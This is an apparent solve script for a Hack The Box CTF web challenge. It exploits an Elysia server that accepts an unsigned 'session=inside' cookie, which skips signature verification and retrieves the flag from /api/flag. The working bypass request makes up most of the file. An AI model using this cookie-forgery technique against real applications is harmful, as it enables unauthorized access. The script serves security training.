#!/usr/bin/env python3
"""
Gatery — HTB CTF Web Challenge
Vulnerability: Signed cookie bypass in Elysia (Bun web framework)

Summary:
  The server uses Elysia with signed cookies (session cookie is signed with a
  random secret). Authentication is based on the session cookie value:
    - 'admin'  → authenticated, can open gate and enter
    - 'inside' → can retrieve the flag via /api/flag

  The admin password is random and unknown, so we cannot login normally.
  However, the server does NOT enforce that the session cookie must be signed.
  If we send an unsigned cookie `session=inside`, Elysia reads the raw value
  and treats it as valid, bypassing signature verification entirely.

  The exploit flow:
    Send POST /api/flag with Cookie: session=inside (unsigned)
    The server reads session.value === 'inside' and returns the flag

Usage:
  python3 solve.py --target http://target:port
"""

import argparse
import sys

import requests


def solve(target: str) -> str:
    """Exploit the signed cookie bypass to retrieve the flag."""
    url = target.rstrip("/") + "/api/flag"

    print(f"[*] Target: {url}")
    print("[*] Sending unsigned cookie: session=inside")
    print("[*] This bypasses Elysia's cookie signature verification...")

    resp = requests.post(
        url,
        cookies={"session": "inside"},
        headers={"Content-Type": "application/json"},
        json={},
    )

    print(f"[*] HTTP {resp.status_code}")
    data = resp.json()
    print(f"[*] Response: {data}")

    if data.get("ok") and "flag" in data:
        return data["flag"]

    if not data.get("ok"):
        msg = data.get("message", "No message")
        print(f"[-] Server error: {msg}")

    return ""


def main():
    parser = argparse.ArgumentParser(
        description="Gatery — signed cookie bypass exploit"
    )
    parser.add_argument(
        "--target",
        "-t",
        default="http://localhost:80",
        help="Target URL (default: http://localhost:80)",
    )
    args = parser.parse_args()

    flag = solve(args.target)
    if flag:
        print(f"\n[+] FLAG: {flag}")
        print("[+] SUCCESS — Challenge solved!")
    else:
        print("\n[-] FAILED — Did not retrieve flag")
        sys.exit(1)


if __name__ == "__main__":
    main()
